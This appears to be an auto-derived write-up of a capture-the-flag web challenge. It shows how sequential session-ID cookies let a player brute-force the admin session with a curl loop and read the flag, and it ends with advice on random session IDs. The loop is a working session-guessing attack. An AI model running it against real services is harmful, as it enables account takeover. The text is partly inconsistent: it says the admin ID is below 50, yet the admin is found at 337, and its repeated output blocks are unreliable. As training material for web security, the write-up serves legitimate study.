# A too small reminder

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FA2D87E7102227D6`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/08 - ATooSmallReminder/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/08%20-%20ATooSmallReminder/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Unknown
**Difficulty:** 

## Description

This API doesn't seem to do anything useful... Discover the admin's secrets! An API with a vulnerable session system. The objective is to access the /admin endpoint as a privileged user.

## Concept

The session cookie is not a JWT, a hash or a complex token: it's simply a sequential integer. This is exactly what the title means: the session ID is a small, predictable, and non-random number. The server assigns IDs sequentially, which means that: The admin logged in at an earlier time His session_id is a number between 1 and 49 We can impersonate the admin simply by guessing his ID This vulnerability is known as Insecure Direct Object Reference (IDOR) applied to session cookies.

## Objective

Reproduce the documented solution for A too small reminder and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Initial Reconnaissance
- Step 2 — Registration and Login
- Step 2 — Registration and Login (command 2)
- Step 2 — Registration and Login (command 3)

## Tools

curl

## Phases

### recon: Step 1 — Initial Reconnaissance

When accessing the site with a simple GET request, we find automatic documentation of available endpoints:

**Expected:** {
  "Endpoints": [
    { "path": "/",        "description": "Accepts GET requests. Returns this small API description." },
    { "path": "/register","description": "Accepts POST requests with 'username' and 'password'. Creates a new account." },
    { "path": "/login",   "description": "Accepts POST requests with 'username' and 'password'. Returns a session cookie." },
    { "path": "/logout",  "description": "Accepts GET requests with a valid session cookie. Destroys the session." },
    { "path": "/admin",   "description": "Accepts GET requests with a valid session cookie." }
  ]
}

### analysis: Step 2 — Registration and Login

We register an account and log in to examine the assigned session cookie: Response: We log in: We immediately notice something unusual in the Set-Cookie header:

```bash
# Registration
curl -s -X POST http://too-small-reminder.challs.olicyber.it/register \
  -H "Content-Type: application/json" \
  -d '{"username": "ciao", "password": "ciao123"}'
```

**Expected:** {"messaggio": "Registrazione avvenuta con successo"}
...
{"messaggio": "Login effettuato con successo. È stato assegnato un id di sessione correttamente."}

### analysis: Step 2 — Registration and Login (command 2)

We register an account and log in to examine the assigned session cookie: Response: We log in: We immediately notice something unusual in the Set-Cookie header:

```bash
curl -s -X POST http://too-small-reminder.challs.olicyber.it/login \
  -H "Content-Type: application/json" \
  -d '{"username": "ciao", "password": "ciao123"}' \
  -c cookies.txt -v
```

**Expected:** {"messaggio": "Registrazione avvenuta con successo"}
...
{"messaggio": "Login effettuato con successo. È stato assegnato un id di sessione correttamente."}

### analysis: Step 2 — Registration and Login (command 3)

We register an account and log in to examine the assigned session cookie: Response: We log in: We immediately notice something unusual in the Set-Cookie header:

Documented artifact:
Set-Cookie: session_id=50; Path=/

**Expected:** {"messaggio": "Registrazione avvenuta con successo"}
...
{"messaggio": "Login effettuato con successo. È stato assegnato un id di sessione correttamente."}

### analysis: Step 3 — Vulnerability Identification

The session cookie is not a JWT, a hash or a complex token: it's simply a sequential integer. This is exactly what the title means: the session ID is a small, predictable, and non-random number. The server assigns IDs sequentially, which means that: The admin logged in at an earlier time His session_id is a number between 1 and 49 We can impersonate the admin simply by guessing his ID This vulnerability is known as Insecure Direct Object Reference (IDOR) applied to session cookies.

Documented artifact:
session_id=50

### exploitation: Step 4 — Session ID Brute Force

We launch a loop over all IDs in the range 1 to our ID, filtering anomalous responses:

```bash
for i in $(seq 1 1000); do
  response=$(curl -s http://too-small-reminder.challs.olicyber.it/admin \
    -H "Cookie: session_id=$i")
  echo "session_id=$i -> $response"
done
```

### analysis: Step 5 — Result

At session_id=337 the server responds differently from all others: Flag: flag{...}

**Expected:** {"messaggio":"Bentornato admin! flag{...}"}

## Lessons Learned

- Session IDs must be random and unpredictable, generated with a CSPRNG (Cryptographically Secure Pseudo-Random Number Generator)
- A secure session ID must have at least 128 bits of entropy
- Never use counters, timestamps, or other predictable values as session identifiers
- This type of attack falls under the IDOR (Insecure Direct Object Reference) category, classified in the OWASP Top 10 under *Broken Access Control

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/08 - ATooSmallReminder/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/08%20-%20ATooSmallReminder/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
